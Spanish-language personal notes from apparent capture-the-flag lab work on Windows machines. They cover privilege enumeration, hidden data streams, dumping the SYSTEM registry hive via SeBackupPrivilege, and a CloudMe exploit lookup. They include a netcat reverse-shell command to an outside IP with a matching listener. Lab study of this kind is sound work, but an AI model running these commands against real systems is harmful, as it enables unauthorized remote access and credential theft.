# comando

Encontrar la flag oculta
```
dir /r /s user.txt        Buscamos la flag
more < xxxxx.txt:root.txt
```

ver el  systeminfo  pero nos da acceso denegado
```
reg query "hklm\software\microsoft\windows nt\currentversion" /v ProductName

HKEY_LOCAL_MACHINE\software\microsoft\windows nt\currentversion
    ProductName    REG_SZ    Windows Server 2019 Standard
```

Flag
```
*Evil-WinRM* PS C:\Users\svc_backup\Desktop> type user.txt
3920bb317a0bef51027e2852be64b543
```

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_Escala de privilegios\_\_\_\_\_\_\_\_\_\_\_\_\_\_

```
cd C:\Users\Administrator
```

Enumeramos privilegios

```
whoami /priv
```

![[image.1.png]]
==SeBackupPrivilege            Back up files and directories  Enabled==

```cd C:\
mkdir Temp
cd Temp
```

Creamos una copia

```
reg save HKLM\SYSTEM SYSTEM
```

|     |     |     |
| --- | --- | --- |
| **systeminfo** | Ver el sistema | Host Name:                 BOUNTY<br>OS Name:                   Microsoft Windows Server 2008 R2 Datacenter<br>OS Version:                6.1.7600 N/A Build 7600 |
| **whoami /priv** |     | SeAssignPrimaryTokenPrivilege Replace a process level token                 Disabled<br>SeIncreaseQuotaPrivilege      Adjust memory quotas for a process           Disabled<br>SeAuditPrivilege              Generate security audits                                              Disabled<br>SeChangeNotifyPrivilege       Bypass traverse checking                                  Enabled<br>==SeImpersonatePrivilege        Impersonate a client after authentication Enabled==<br>SeIncreaseWorkingSetPrivilege Increase a process working set                Disabled |
| **net users**<br><br>**net users  "usuario"** | vemos los usuarios<br>Vemos el usuario y permiso |     |
| **dir -force o attrib** | archivos ocultos |     |
| **ps-fawwx** |     | Para administradores de sistemas, ps es una herramienta de uso frecuente. Se utiliza para enumerar los procesos que se están ejecutando actualmente en su sistema con una variedad de modos de filtro y visualización disponibles a través de indicadores y argumentos.<br><br>El comando Ps viene con muchas opciones para manipular las salidas. Extrae toda la información de los procesos del sistema de archivos virtual / proc.<br><br><http://cosaslibres.com.co/ayuda-en-linux/man-comandos-linux/comando-ps-linux/><br><https://tecnotec.es/11-usos-del-comando-ps-en-linux/><br><br>```<br>f    formato "forest" ("bosque") de familias en forma de árbol<br>a    muestra también los procesos de otros usuarios<br>w    Salida ancha (wide): no se truncan las líneas de comando para  que<br>    quepan  en una  línea. Para ser exactos, cada w que se especifica<br>    añadirá una posible línea  a  la  salida.  Si  el  espacio no  se<br>    necesita, no se usa. Puede usar hasta 100 w's<br>x    muestra procesos que no están controlados por ninguna terminal<br>``` |

|     |     |     |
| --- | --- | --- |
| **netstat -nat** | Puertos abiertos | puertos abiertos desde la maquina victima |
| **netstat -tunap \| grep :80** | Puertos abieros | vemos el puerto abierto en escucha en proceso |
| **lsof -i:445** | Para saber si un puerto esta compartido |     |
| **tasklist** | Enumera  en orden los puertos abieros con sus procesos | ```<br>Image Name                    PID Session Name        Session#    Mem Usage<br>bankv2.exe                    1676                            0        192 K<br><br><br>``` |
|     |     |     |

Escalar en Directorios

|     |     |
| --- | --- |
| cd C:\\Users |     |
|     |     |

|     |     |
| --- | --- |
| Escala de privilegios | cd C:\\Windows/Temp |

**==cambiar de shell widnows==**

|     |     |
| --- | --- |
| ```<br>%temp%\nc.exe -e cmd 10.10.14.17 443<br>``` |     |
| ```<br>rlwrap nc -nlvp 443<br>``` |     |

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_copiar del parrot a la maquina victima
![[image.png]]

# Comandos windows

dir /r /s  para ver archivos ocultos detras
para leerlos ejemplo **more < hm.txt:root.txt:$DATA**


ver el systeminfo pero nos da acceso denegado

~~~
 reg query "hklm\software\microsoft\windows nt\currentversion" /v ProductName
~~~



Buscar algun archivos en Windows 

~~~
>dir /r /s archivo.xx
~~~

____________Escala de privilegios_____________BOF______________________________

#### nalysis de vulnerabilidad Privesc con WINPEAS

```
cd c:\Windows\Temp
mkdir recon
cd recon
```


Ver puertos en la maquina victima abiernos 

~~~
netstat%20-nat
netstat -nat
~~~

Buscamos vulnerabilidades 


~~~
searchsploit cloudme

CloudMe 1.11.2 - Buffer Overflow (PoC)         | windows/remote/48389.py

searchsploit -x 48389.py #-- vemos el archivo 

~~~

Descargamos 

https://www.cloudme.com/downloads/CloudMe_1112.exe

minuto 1:13
- Herramienta: [[evil-winrm|evil-winrm]]
